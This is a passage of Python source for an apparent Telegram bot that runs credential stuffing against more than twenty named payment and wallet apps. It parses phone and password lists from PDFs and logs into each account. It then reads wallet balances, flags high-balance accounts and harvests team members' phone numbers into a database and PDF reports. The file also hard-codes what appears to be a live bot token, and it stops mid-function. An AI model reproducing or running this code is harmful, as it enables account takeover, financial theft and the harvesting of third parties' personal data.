import io
import re
import json
import sqlite3
import asyncio
import hashlib
import traceback
import os
from datetime import datetime
import PyPDF2
import aiohttp
from reportlab.lib.pagesizes import A4
from reportlab.platypus import SimpleDocTemplate, Table, TableStyle
from reportlab.lib import colors
from reportlab.lib.units import inch
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ConversationHandler, CallbackQueryHandler, ContextTypes
from telegram.error import RetryAfter, TimedOut, NetworkError, Forbidden, BadRequest

# ==================== CONFIGURATION ====================
BOT_TOKEN = "9023662554:AAEHizeLAGK7UXaVejkyvF2EGCr-CAyiBTc" 
OWNER_ID = 6723179901
FIXED_DELAY = 3.0
HIGH_BALANCE_THRESHOLD = 1000.0

DB_PATH = "all_in_one_bot.db"
CUSTOM_APIS_FILE = "custom_apis.json"

user_data_store = {}
is_processing = False

WAIT_API_SELECT = 1
WAIT_PDF = 2
WAIT_NUM_API = 3
WAIT_NUM_INPUT = 4
API_MENU = 10
API_ADD = 11
API_EDIT_SELECT = 12
API_EDIT_DATA = 13
API_REMOVE_SELECT = 14

# ==================== DEFAULT APIs ====================
DEFAULT_APIS = {
    "penguinpay": {"name": "PenguinPay", "login_url": "https://api.penguinpay-app.com/app/auth/login", "wallet_url": "https://api.penguinpay-app.com/app/user/account/wallet", "origin": "https://app-web.penguinpay-app.com", "referer": "https://app-web.penguinpay-app.com/"},
    "showpay": {"name": "ShowPay", "login_url": "https://api.showpay-web.com/app/auth/login", "wallet_url": "https://api.showpay-web.com/app/user/account/wallet", "origin": "https://app-web.showpay-web.com", "referer": "https://app-web.showpay-web.com/"},
    "atg": {"name": "ATG", "login_url": "https://api.atg-game.com/app/auth/login", "wallet_url": "https://api.atg-game.com/app/user/account/wallet", "origin": "https://app-web.atg-game.com", "referer": "https://app-web.atg-game.com"},
    "rs": {"name": "RS", "login_url": "https://api.rswallet-app.com/app/auth/login", "wallet_url": "https://api.rswallet-app.com/app/user/account/wallet", "origin": "https://app-web.rswallet-app.com", "referer": "https://app-web.rswallet-app.com"},
    "swift": {"name": "Swift", "login_url": "https://api.swiftwallet-app.com/app/auth/login", "wallet_url": "https://api.swiftwallet-app.com/app/user/account/wallet", "origin": "https://app-web.swiftwallet-app.com", "referer": "https://app-web.swiftwallet-app.com/login"},
    "miller": {"name": "Miller", "login_url": "https://api.millerpay-app.com/app/auth/login", "wallet_url": "https://api.millerpay-app.com/app/user/account/wallet", "origin": "https://app-web.millerpay-app.com", "referer": "https://app-web.millerpay-app.com"},
    "top": {"name": "TopPay", "login_url": "https://api.toppay-web.com/app/auth/login", "wallet_url": "https://api.toppay-web.com/app/user/account/wallet", "origin": "https://app.toppay-web.com", "referer": "https://app.toppay-web.com/"},
    "smart": {"name": "Smart", "login_url": "https://api.smartwallet-app.com/app/auth/login", "wallet_url": "https://api.smartwallet-app.com/app/user/account", "origin": "https://app-web.smartwallet-app.com", "referer": "https://app-web.smartwallet-app.com"},
    "east": {"name": "East", "login_url": "https://api.eastpay-wallet.com/app/auth/login", "wallet_url": "https://api.eastpay-wallet.com/app/user/account/wallet", "origin": "https://app-web.eastpay-wallet.com", "referer": "https://app-web.eastpay-wallet.com"},
    "paysetu": {"name": "Paysetu", "login_url": "https://api.paysetu-app.com/app/auth/login", "wallet_url": "https://api.paysetu-app.com/app/user/account/wallet", "origin": "https://app-web.paysetu-app.com", "referer": "https://app-web.paysetu-app.com/login"},
    "autumn": {"name": "Autumn", "login_url": "https://api.masalape.com/app/auth/login", "wallet_url": "https://api.masalape.com/app/user/account/wallet", "origin": "https://app-web.autumnpe.com", "referer": "https://app-web.autumnpe.com/login?code=farnmoneyn5t"},
    "mobius": {"name": "Mobius", "login_url": "https://api.mobiuspe-app.com/app/auth/login", "wallet_url": "https://api.mobiuspe-app.com/app/user/account/wallet", "origin": "https://app-web.mobiuspe-app.com", "referer": "https://app-web.mobiuspe-app.com/login?code=earnmoney4gb"},
    "tata": {"name": "Tata", "login_url": "https://api.tatapay-web.com/app/auth/login", "wallet_url": "https://api.tatapay-web.com/app/user/account/wallet", "origin": "https://app-web.tatapay-web.com", "referer": "https://app-web.tatapay-web.com/login?code=0dashowpa4ry"},
    "o": {"name": "O", "login_url": "https://api.opay-app.com/app/auth/login", "wallet_url": "https://api.opay-app.com/app/user/account/wallet", "origin": "https://app-web.opay-app.com", "referer": "https://app-web.opay-app.com/login"},
    "shark": {"name": "Shark", "login_url": "https://api.sharkpay-app.com/app/auth/login", "wallet_url": "https://api.sharkpay-app.com/app/user/account/wallet", "origin": "https://app-web.sharkpay-app.com", "referer": "https://app-web.sharkpay-app.com/login"},
    "ola": {"name": "Ola", "login_url": "https://api.app-olapay.com/app/auth/login", "wallet_url": "https://api.app-olapay.com/app/user/account/wallet", "origin": "https://app-web.app-olapay.com", "referer": "https://app-web.app-olapay.com/login"},
    "hoyo": {"name": "Hoyo", "login_url": "https://api.hoyopay-app.com/app/auth/login", "wallet_url": "https://api.hoyopay-app.com/app/user/account/wallet", "origin": "https://app-web.hoyopay-app.com", "referer": "https://app-web.hoyopay-app.com/login"},
    "knight": {"name": "Knight", "login_url": "https://api.knightpay-web.com/app/auth/login", "wallet_url": "https://api.knightpay-web.com/app/user/account/wallet", "origin": "https://app-web.knightpay-web.com", "referer": "https://app-web.knightpay-web.com/"},
    "spring": {"name": "Spring", "login_url": "https://api.springpay-app.com/app/auth/login", "wallet_url": "https://api.springpay-app.com/app/user/account/wallet", "origin": "https://app-web.springpay-app.com", "referer": "https://app-web.springpay-app.com/login"},
    "youngpay": {"name": "YoungPay", "login_url": "https://api.youngpay-web.com/app/auth/login", "wallet_url": "https://api.youngpay-web.com/app/user/account/wallet", "origin": "https://app-web.youngpay-web.com", "referer": "https://app-web.youngpay-web.com/login"},
    "sp": {"name": "SP", "login_url": "https://api.show-game.com/app/auth/login", "wallet_url": "https://api.show-game.com/app/user/account/wallet", "origin": "https://app-web.show-game.com", "referer": "https://app-web.show-game.com/login"},
    "gopay": {"name": "Gopay", "login_url": "https://api.gopay-web.com/app/auth/login", "wallet_url": "https://api.gopay-web.com/app/user/account/wallet", "origin": "https://app-web.gopay-web.com", "referer": "https://app-web.gopay-web.com/login"},
}

# ==================== DB & API MANAGEMENT ====================
def init_db():
    try:
        with sqlite3.connect(DB_PATH) as conn:
            c = conn.cursor()
            
            c.execute("""CREATE TABLE IF NOT EXISTS hits (
                id INTEGER PRIMARY KEY AUTOINCREMENT, queue_id INTEGER, api_key TEXT, api_name TEXT, 
                phone TEXT, password TEXT, balance TEXT, user_id TEXT)""")
            
            c.execute("""CREATE TABLE IF NOT EXISTS team_members (
                id INTEGER PRIMARY KEY AUTOINCREMENT, member_phone TEXT, password TEXT, extracted_from TEXT)""")
            
            c.execute("PRAGMA table_info(team_members)")
            columns = [col[1] for col in c.fetchall()]
            if "group_id" not in columns:
                c.execute("ALTER TABLE team_members ADD COLUMN group_id INTEGER DEFAULT 1")
                print("✅ DB Migration: Added group_id column to team_members.")
                
            c.execute("""CREATE TABLE IF NOT EXISTS queue (
                id INTEGER PRIMARY KEY AUTOINCREMENT, file_name TEXT, credentials_json TEXT, apis_json TEXT, 
                status TEXT DEFAULT 'pending', progress_json TEXT DEFAULT '{}')""")
                
            c.execute("""CREATE TABLE IF NOT EXISTS bot_state (
                key TEXT PRIMARY KEY, value TEXT)""")
                
            c.execute("INSERT OR IGNORE INTO bot_state (key, value) VALUES ('current_group', '1')")
            
            conn.commit()
            c.execute("UPDATE queue SET status = 'pending' WHERE status = 'processing'")
            conn.commit()
    except Exception as e:
        print(f"DB Init Error: {e}")

def get_current_group():
    try:
        with sqlite3.connect(DB_PATH) as conn:
            c = conn.cursor()
            c.execute("SELECT value FROM bot_state WHERE key='current_group'")
            return int(c.fetchone()[0])
    except: return 1

def load_custom_apis():
    if os.path.exists(CUSTOM_APIS_FILE):
        try:
            with open(CUSTOM_APIS_FILE, "r") as f: return json.load(f)
        except: return {}
    return {}

def save_custom_apis(custom_apis):
    try:
        with open(CUSTOM_APIS_FILE, "w") as f: json.dump(custom_apis, f, indent=2)
        return True
    except: return False

def get_all_apis():
    apis = dict(DEFAULT_APIS)
    custom = load_custom_apis()
    for k, v in custom.items():
        if v.get("deleted"):
            if k in apis: del apis[k]
        else:
            apis[k] = v
    return apis

# ==================== HELPERS ====================
def log(msg):
    print(f"[{datetime.now().strftime('%H:%M:%S')}] {msg}")

def clean_phone(phone_str):
    try:
        digits = re.sub(r"\D", "", str(phone_str))
        if len(digits) == 12 and digits.startswith("91"): return digits[2:]
        if len(digits) == 10: return digits
        if len(digits) > 10: return digits[-10:]
    except: pass
    return None

def extract_session_key(res):
    if not isinstance(res, dict): return None
    def _find(obj, key):
        if isinstance(obj, dict):
            for k, v in obj.items():
                if k == key: return v
                r = _find(v, key)
                if r: return r
        elif isinstance(obj, list):
            for i in obj:
                r = _find(i, key)
                if r: return r
        return None
    sk = _find(res, "sessionKey") or _find(res, "token") or _find(res, "accessToken")
    return sk

def extract_user_id(res):
    if not isinstance(res, dict): return None
    def _find(obj, key):
        if isinstance(obj, dict):
            for k, v in obj.items():
                if k == key: return v
                r = _find(v, key)
                if r: return r
        elif isinstance(obj, list):
            for i in obj:
                r = _find(i, key)
                if r: return r
        return None
    return _find(res, "userId") or _find(res, "user_id") or _find(res, "id")

def generate_signature(data, session_key):
    try:
        sorted_items = sorted(data.items())
        query_string = "&".join([f"{k}={v}" for k, v in sorted_items])
        return hashlib.md5(f"{query_string}&{session_key}".encode()).hexdigest()
    except: return None

def extract_creds_from_pdf(pdf_bytes):
    credentials = []
    try:
        reader = PyPDF2.PdfReader(io.BytesIO(pdf_bytes))
        current_phone, current_password = None, None
        for page in reader.pages:
            text = page.extract_text()
            if not text: continue
            for line in text.split("\n"):
                line = line.strip()
                if not line: continue
                numbers = re.findall(r"\b\d{10}\b", line)
                if numbers:
                    for num in numbers:
                        cleaned = clean_phone(num)
                        if cleaned:
                            if current_phone and current_password:
                                credentials.append({"phone": current_phone, "password": current_password})
                            current_phone = cleaned
                            current_password = None
                            remaining = re.sub(r"\b\d{10}\b", "", line).strip()
                            if remaining: current_password = remaining
                else:
                    if current_phone and not current_password: current_password = line
                    elif current_phone and current_password:
                        credentials.append({"phone": current_phone, "password": current_password})
                        current_phone, current_password = None, None
            if current_phone and current_password:
                credentials.append({"phone": current_phone, "password": current_password})
                current_phone, current_password = None, None
    except: pass
    return credentials

def generate_pdf(hits, title, is_team=False):
    try:
        buf = io.BytesIO()
        doc = SimpleDocTemplate(buf, pagesize=A4)
        if is_team:
            data = [["Phone", "Password", "Extracted From"]]
            for h in hits: data.append([h["phone"], h["password"], h["extracted_from"]])
        else:
            data = [["Phone", "Password", "Balance", "User ID", "API"]]
            for h in hits: data.append([h["phone"], h["password"], h["balance"], h["user_id"], h["api_name"]])
            
        table = Table(data, colWidths=[1.2*inch, 1.2*inch, 1*inch, 1*inch, 1.2*inch] if not is_team else [1.5*inch, 1.5*inch, 2*inch], repeatRows=1)
        table.setStyle(TableStyle([
            ("BACKGROUND", (0, 0), (-1, 0), colors.grey),
            ("TEXTCOLOR", (0, 0), (-1, 0), colors.whitesmoke),
            ("ALIGN", (0, 0), (-1, -1), "CENTER"),
            ("FONTNAME", (0, 0), (-1, 0), "Helvetica-Bold"),
            ("BACKGROUND", (0, 1), (-1, -1), colors.beige),
            ("GRID", (0, 0), (-1, -1), 1, colors.black)
        ]))
        doc.build([table])
        return buf.getvalue(), f"{title}.pdf"
    except Exception as e:
        log(f"PDF Gen Error: {e}")
        return None, None

# ==================== CORE LOGIC ====================
async def extract_team(session, headers, sk, uid, phone, password, api_info):
    extracted_members = []
    current_group = get_current_group()
    try:
        team_url = api_info["login_url"].replace("/app/auth/login", "/app/user/team/info")
        if team_url == api_info["login_url"]: return extracted_members
        
        page, size, max_pages = 1, 100, 20
        while page <= max_pages:
            payload = {"page": page, "size": size, "ts": int(datetime.now().timestamp() * 1000), "userId": int(uid) if str(uid).isdigit() else uid}
            sig = generate_signature(payload, sk)
            if not sig: break
            
            team_headers = {**headers, "signature": sig}
            async with session.post(team_url, json=payload, headers=team_headers, timeout=10) as resp:
                if resp.status != 200: break
                res = await resp.json()
                if not isinstance(res, dict) or res.get("code") != 200: break
                
                data = res.get("data") or {}
                team_list = data.get("list") or []
                if not team_list: break
                
                with sqlite3.connect(DB_PATH) as conn:
                    c = conn.cursor()
                    for member in team_list:
                        if isinstance(member, dict):
                            m_phone = clean_phone(member.get("phone"))
                            if m_phone:
                                extracted_members.append(m_phone)
                                c.execute("SELECT id FROM team_members WHERE member_phone=? AND password=?", (m_phone, password))
                                if not c.fetchone():
                                    c.execute("INSERT INTO team_members (member_phone, password, extracted_from, group_id) VALUES (?,?,?,?)", 
                                                 (m_phone, password, phone, current_group))
                    conn.commit()
                
                total = data.get("total")
                if total is not None and page * size >= total: break
                if len(team_list) < size: break
                page += 1
    except Exception as e:
        log(f"Team Extract Err [{api_info['name']}]: {e}")
    return extracted_members

async def check_and_extract(session, api_info, phone, password, do_team=True):
    headers = {"accept": "application/json", "content-type": "application/json", "origin": api_info["origin"], "referer": api_info["referer"], "user-agent": "Mozilla/5.0"}
    try:
        async with session.post(api_info["login_url"], json={"phone": phone, "password": password}, headers=headers, timeout=15) as resp:
            if resp.status != 200: return None
            res = await resp.json()
            if not isinstance(res, dict) or res.get("code") != 200: return None
            
            sk = extract_session_key(res)
            uid = extract_user_id(res)
            if not sk or not uid: return None
            
            balance = "0.00"
            if api_info.get("wallet_url"):
                w_payload = {"ts": int(datetime.now().timestamp() * 1000), "userId": int(uid) if str(uid).isdigit() else uid}
                w_headers = {**headers, "signature": generate_signature(w_payload, sk)}
                try:
                    async with session.post(api_info["wallet_url"], json=w_payload, headers=w_headers, timeout=10) as wresp:
                        wres = await wresp.json()
                        if wres.get("code") == 200:
                            bal = wres.get("data", {}).get("xtoken") or wres.get("data", {}).get("balance")
                            if bal is not None: balance = f"{float(bal):.2f}"
                except: pass
            
            team_members = []
            if do_team:
                team_members = await extract_team(session, headers, sk, uid, phone, password, api_info)
            
            return {"phone": phone, "password": password, "balance": balance, "user_id": uid, "team": team_members}
    except Exception:
        return None

# ==================== WORKERS ====================
async def run_api_worker(session, api_key, api_info, creds, progress_dict, update, context, user_id, queue_id):
    start_index = progress_dict.get(api_key, 0)
    total = len(creds)
    
    for i in range(start_index, total):
        if user_data_store.get(user_id, {}).get("stop_flag"): break
            
        cred = creds[i]
        res = await check_and_extract(session, api_info, cred["phone"], cred["password"], do_team=True)
        
        if res:
            try:
                if float(res["balance"]) >= HIGH_BALANCE_THRESHOLD:
                    await context.bot.send_message(user_id, f"🚨 *HIGH BALANCE!*\n📱 `{res['phone']}`\n💰 *{res['balance']}*\n📡 {api_info['name']}", parse_mode="Markdown")
            except: pass
            
            with sqlite3.connect(DB_PATH) as conn:
                conn.execute("INSERT INTO hits (queue_id, api_key, api_name, phone, password, balance, user_id) VALUES (?,?,?,?,?,?,?)",
                             (queue_id, api_key, api_info["name"], res["phone"], res["password"], res["balance"], res["user_id"]))
                conn.commit()
                
        progress_dict[api_key] = i + 1
        if (i + 1) % 20 == 0 or (i + 1) == total:
            with sqlite3.connect(DB_PATH) as conn:
                conn.execute("UPDATE queue SET progress_json = ? WHERE id = ?", (json.dumps(progress_dict), queue_id))
                conn.commit()
        await asyncio.sleep(FIXED_DELAY)

async def process_pdf_task(context, queue_id, file_name, creds_json, apis_json, progress_json):
    user_data_store[OWNER_ID] = {"stop_flag": False}
    creds = json.loads(creds_json)
    selected_apis = json.loads(apis_json)
    progress_dict = json.loads(progress_json) if progress_json else {k: 0 for k in selected_apis}
    
    all_apis = get_all_apis()
    apis_dict = {k: all_apis[k] for k in selected_apis if k in all_apis}
    
    await context.bot.send_message(OWNER_ID, f"🚀 *Started:* `{file_name}`\n📡 APIs: {len(apis_dict)} | 🔢 Accounts: {len(creds)}", parse_mode="Markdown")

    timeout = aiohttp.ClientTimeout(total=30, connect=10)
    async with aiohttp.ClientSession(timeout=timeout) as session:
        tasks = []
        for k, v in apis_dict.items():
            if progress_dict.get(k, 0) < len(creds):
                tasks.append(asyncio.create_task(run_api_worker(session, k, v, creds, progress_dict, None, context, OWNER_ID, queue_id)))
        if tasks: await asyncio.gather(*tasks, return_exceptions=True)

    if user_data_store.get(OWNER_ID, {}).get("stop_flag"):
        with sqlite3.connect(DB_PATH) as conn:
            conn.execute("UPDATE queue SET status = 'paused', progress_json = ? WHERE id = ?", (json.dumps(progress_dict), queue_id))
            conn.commit()
        await context.bot.send_message(OWNER_ID, f"⏸️ *PAUSED:* `{file_name}`.\nThe entire queue is now stopped. Use /resume to continue.", parse_mode="Markdown")
        return

    with sqlite3.connect(DB_PATH) as conn:
        c = conn.cursor()
        c.execute("SELECT phone, password, balance, user_id, api_name FROM hits WHERE queue_id=?", (queue_id,))
        hits = [{"phone": r[0], "password": r[1], "balance": r[2], "user_id": r[3], "api_name": r[4]} for r in c.fetchall()]
        
    if hits:
        pdf_bytes, pdf_name = generate_pdf(hits, file_name.replace(".pdf", "_SUCCESS"))
        if pdf_bytes:
            await context.bot.send_document(OWNER_ID, document=io.BytesIO(pdf_bytes), filename=pdf_name, caption=f"✅ Completed: `{file_name}`\nHits: {len(hits)}", parse_mode="Markdown")
            
    with sqlite3.connect(DB_PATH) as conn:
        conn.execute("UPDATE queue SET status = 'completed' WHERE id = ?", (queue_id,))
        conn.commit()
    await context.bot.send_message(OWNER_ID, f"🎉 Finished processing `{file_name}`.", parse_mode="Markdown")

async def queue_worker(context: ContextTypes.DEFAULT_TYPE):
    global is_processing
    if is_processing: return
    
    queue_id = None
    try:
        with sqlite3.connect(DB_PATH) as conn:
            c = conn.cursor()
            
            paused_check = c.execute("SELECT COUNT(*) FROM queue WHERE status='paused'").fetchone()[0]
            if paused_check > 0:
                return 

            c.execute("SELECT id, file_name, credentials_json, apis_json, progress_json FROM queue WHERE status='pending' LIMIT 1")
            row = c.fetchone()
            if not row: return
            queue_id, file_name, creds_json, apis_json, prog_json = row
            c.execute("UPDATE queue SET status='processing' WHERE id=?", (queue_id,))
            conn.commit()
            
        is_processing = True
        await process_pdf_task(context, queue_id, file_name, creds_json, apis_json, prog_json)
        
    except Exception as e:
        log(f"Queue Err: {e}")
        if queue_id:
            with sqlite3.connect(DB_PATH) as conn:
                conn.execute("UPDATE queue SET status='pending' WHERE id=?", (queue_id,))
                conn.commit()
    finally:
        is_processing = False

# ==================== TELEGRAM HANDLERS ====================
async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID: return
    
    if OWNER_ID not in user_data_store:
        user_data_store[OWNER_ID] = {"stop_flag": False, "selected_apis": []}
    else:
        user_data_store[OWNER_ID]["selected_apis"] = []
        
    return await show_api_menu(update, context)

async def show_api_menu(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    user_id = query.from_user.id if query else update.effective_user.id
    selected = user_data_store[user_id].get("selected_apis", [])
    all_apis = get_all_apis()
    
    keyboard, row = [], []
    for k, v in all_apis.items():
        icon = "✅" if k in selected else "❌"
        row.append(InlineKeyboardButton(f"{icon} {v['name']}", callback_data=f"toggle_{k}"))
        if len(row) == 2: keyboard.append(row); row = []
    if row: keyboard.append(row)
    
    keyboard.append([InlineKeyboardButton("🚀 ALL APIs", callback_data="select_all")])
    keyboard.append([InlineKeyboardButton("Confirm & Upload PDF", callback_data="confirm_api")])
    
    text = f"🎯 *Select APIs ({len(selected)}/{len(all_apis)})*\nTap to toggle:"
    
    try:
        if query: await query.edit_message_text(text, reply_markup=InlineKeyboardMarkup(keyboard), parse_mode="Markdown")
        else: await update.message.reply_text(text, reply_markup=InlineKeyboardMarkup(keyboard), parse_mode="Markdown")
    except BadRequest: pass
    return WAIT_API_SELECT

async def toggle_api(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    user_id = query.from_user.id
    if user_id not in user_data_store: user_data_store[user_id] = {"selected_apis": []}
    
    api_key = query.data.split("_")[1]
    selected = user_data_store[user_id].get("selected_apis", [])
    if api_key in selected: selected.remove(api_key)
    else: selected.append(api_key)
    user_data_store[user_id]["selected_apis"] = selected
    return await show_api_menu(update, context)

async def select_all_apis(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    user_id = query.from_user.id
    if user_id not in user_data_store: user_data_store[user_id] = {"selected_apis": []}
    
    all_apis = get_all_apis()
    selected = user_data_store[user_id].get("selected_apis", [])
    if len(selected) == len(all_apis): user_data_store[user_id]["selected_apis"] = []
    else: user_data_store[user_id]["selected_apis"] = list(all_apis.keys())
    return await show_api_menu(update, context)

async def confirm_apis(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    selected = user_data_store[query.from_user.id].get("selected_apis", [])
    if not selected:
        await query.answer("⚠️ Select at least 1 API!", show_alert=True)
        return WAIT_API_SELECT
    await query.edit_message_text(f"✅ *{len(selected)} APIs Selected.*\n\n📄 Upload your PDF now (You can send multiple PDFs one by one):", parse_mode="Markdown")
    return WAIT_PDF

async def change_apis_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    user_data_store[OWNER_ID]["selected_apis"] = [] 
    return await show_api_menu(update, context)

async def handle_pdf(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if user_id != OWNER_ID: return

    selected_keys = user_data_store.get(user_id, {}).get("selected_apis", [])
    if not selected_keys: 
        return await update.message.reply_text("⚠️ No APIs selected. Use /start to select APIs.")
        
    file = await update.message.document.get_file()
    creds = extract_creds_from_pdf(await file.download_as_bytearray())
    
    if not creds: return await update.message.reply_text("❌ Invalid PDF. Needs `Phone Password` format.")
        
    file_name = update.message.document.file_name
    with sqlite3.connect(DB_PATH) as conn:
        conn.execute("INSERT INTO queue (file_name, credentials_json, apis_json) VALUES (?, ?, ?)", 
                     (file_name, json.dumps(creds), json.dumps(selected_keys)))
        conn.commit()
        pending = conn.execute("SELECT COUNT(*) FROM queue WHERE status='pending'").fetchone()[0]
        
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("🔄 Select Different APIs", callback_data="change_apis")]
    ])
        
    await update.message.reply_text(
        f"✅ PDF Added to Queue!\n📄 File: `{file_name}`\n🔢 Accounts: `{len(creds)}`\n📍 Queue Position: `{pending}`\n\n📥 *Send another PDF (Same APIs) OR click below to change APIs.*", 
        reply_markup=kb,
        parse_mode="Markdown"
    )
    
    return WAIT_PDF

async def cancel_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text("✅ Stopped taking PDFs. Bot will now process the queue in the background.\n\nUse /check to see progress.")
    return ConversationHandler.END

# ==================== NEW PENDING COMMANDS ====================
async def pending_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID: return
    
    with sqlite3.connect(DB_PATH) as conn:
        c = conn.cursor()
        c.execute("SELECT id, file_name, credentials_json FROM queue WHERE status='pending' ORDER BY id ASC")
        pending_list = c.fetchall()
        
    if not pending_list:
        return await update.message.reply_text("✅ *No pending PDFs in the queue.*", parse_mode="Markdown")
        
    text = "⏳ *Pending PDFs in Queue:*\n\n"
    keyboard = []
    
    for i, (q_id, f_name, creds_json) in enumerate(pending_list[:15], 1):
        try: acc_count = len(json.loads(creds_json))
        except: acc_count = "?"
        
        text += f"{i}. `{f_name}` ({acc_count} accounts)\n"
        keyboard.append([InlineKeyboardButton(f"🗑️ Remove {f_name[:12]}...", callback_data=f"del_pending_{q_id}")])
        
    if len(pending_list) > 15:
        text += f"\n_...and {len(pending_list) - 15} more pending._\n"
        
    await update.message.reply_text(text, reply_markup=InlineKeyboardMarkup(keyboard), parse_mode="Markdown")

async def delete_pending_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    
    q_id = int(query.data.replace("del_pending_", ""))
    
    with sqlite3.connect(DB_PATH) as conn:
        c = conn.cursor()
        c.execute("SELECT file_name FROM queue WHERE id=?", (q_id,))
        row = c.fetchone()
        
        if row:
            f_name = row[0]
            c.execute("DELETE FROM queue WHERE id=?", (q_id,))
            conn.commit()
            await query.edit_message_text(f"🗑️ *Removed:* `{f_name}` from queue.", parse_mode="Markdown")
        else:
            await query.edit_message_text("❌ File not found (might have already been processed).", parse_mode="Markdown")

# ==================== CHECK & TEAM & NEWPDF ====================
async def check_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID: return
    
    try:
        with sqlite3.connect(DB_PATH) as conn:
            c = conn.cursor()
            pending = c.execute("SELECT COUNT(*) FROM queue WHERE status='pending'").fetchone()[0]
            paused = c.execute("SELECT COUNT(*) FROM queue WHERE status='paused'").fetchone()[0]
            processing = c.execute("SELECT COUNT(*) FROM queue WHERE status='processing'").fetchone()[0]
            completed = c.execute("SELECT COUNT(*) FROM queue WHERE status='completed'").fetchone()[0]
            hits_cnt = c.execute("SELECT COUNT(*) FROM hits").fetchone()[0]
            
            total_master = c.execute("SELECT COUNT(*) FROM team_members").fetchone()[0]
            curr_grp = get_current_group()
            curr_session = c.execute("SELECT COUNT(*) FROM team_members WHERE group_id=?", (curr_grp,)).fetchone()[0]
            
            processing_row = c.execute("SELECT file_name, progress_json, credentials_json FROM queue WHERE status='processing' LIMIT 1").fetchone()
            
        text = (f"📊 **Current Status**\n\n"
                f"⏳ Pending: {pending} | ⏸️ Paused: {paused}\n"
                f"⚙️ Processing: {processing} | ✅ Done: {completed}\n\n"
                f"🎯 Total Hits: {hits_cnt}\n"
                f"👥 Master PDF Total (All Sessions): *{total_master}*\n"
                f"📁 Current Session (Group {curr_grp}): *{curr_session}*\n")
                
        if processing_row:
            p_file, p_prog, p_creds = processing_row
            prog_dict = json.loads(p_prog) if p_prog else {}
            total_accs = len(json.loads(p_creds))
            
            text += f"\n📄 *Current File:* `{p_file}`\n"
            text += f"*(Total {total_accs} accounts per API)*\n"
            for api_k, done in prog_dict.items():
                api_name = get_all_apis().get(api_k, {}).get("name", api_k)
                text += f"  • {api_name}: {done}/{total_accs}\n"
                
        await update.message.reply_text(text, parse_mode="Markdown")
    except Exception as e:
        await update.message.reply_text(f"❌ Error reading status: {e}")

async def team_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID: return
    
    with sqlite3.connect(DB_PATH) as conn:
        c = conn.cursor()
        c.execute("SELECT DISTINCT group_id FROM team_members ORDER BY group_id ASC")
        groups = [r[0] for r in c.fetchall()]
        
    if not groups: return await update.message.reply_text("❌ No team members extracted yet.")
        
    for g_id in groups:
        with sqlite3.connect(DB_PATH) as conn:
            c = conn.cursor()
            c.execute("SELECT member_phone, password, extracted_from FROM team_members WHERE group_id=?", (g_id,))
            team = c.fetchall()
            
        if team:
            hits = [{"phone": r[0], "password": r[1], "extracted_from": r[2]} for r in team]
            pdf_bytes, filename = generate_pdf(hits, f"TEAM_MASTER_{g_id}", is_team=True)
            if pdf_bytes: 
                await update.message.reply_document(document=io.BytesIO(pdf_bytes), filename=filename, caption=f"👥 Master PDF {g_id} | Total: {len(team)}")

async def newpdf_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID: return
    try:
        with sqlite3.connect(DB_PATH) as conn:
            c = conn.cursor()
            c.execute("UPDATE bot_state SET value = CAST(value AS INTEGER) + 1 WHERE key='current_group'")
            c.execute("SELECT value FROM bot_state WHERE key='current_group'")
            new_group = int(c.fetchone()[0])
            conn.commit()
        
        await update.message.reply_text(f"✅ *New Master PDF Group Started!* (Group {new_group})\n\nAb jo bhi team members extract honge, wo `TEAM_MASTER_{new_group}.pdf` me jayenge.", parse_mode="Markdown")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {e}")

async def stop_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID: return
    if is_processing:
        user_data_store[OWNER_ID]["stop_flag"] = True
        await update.message.reply_text("🛑 Stop signal sent. *Poori queue pause ho jayegi* after current attempt.\nUse /resume to continue.", parse_mode="Markdown")
    else: await update.message.reply_text("⚠️ No active process.")

async def resume_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID: return
    with sqlite3.connect(DB_PATH) as conn:
        c = conn.cursor()
        paused = c.execute("SELECT COUNT(*) FROM queue WHERE status='paused'").fetchone()[0]
        if paused == 0: return await update.message.reply_text("⚠️ No paused processes.")
        c.execute("UPDATE queue SET status='pending' WHERE status='paused'")
        conn.commit()
    await update.message.reply_text(f"▶️ Resumed {paused} paused PDF(s). Queue is back online.", parse_mode="Markdown")

# ==================== /NUMBER COMMAND (FIXED FOR PDF) ====================
async def number_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID: return
    user_data_store.setdefault(OWNER_ID, {})["stop_flag"] = True 
    
    apis = get_all_apis()
    kb = [[InlineKeyboardButton("🌐 ALL APIs", callback_data="numapi_ALL")]]
    row = []
    for k, v in apis.items():
        row.append(InlineKeyboardButton(v["name"], callback_data=f"numapi_{k}"))
        if len(row) == 2: kb.append(row); row = []
    if row: kb.append(row)
    
    await update.message.reply_text("🛑 Process Stopped (if running).\n\nSelect API for Single Check:", reply_markup=InlineKeyboardMarkup(kb))
    return WAIT_NUM_API

async def handle_num_api(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    api_key = query.data.replace("numapi_", "")
    user_data_store.setdefault(query.from_user.id, {})["num_api"] = api_key
    
    await query.edit_message_text(
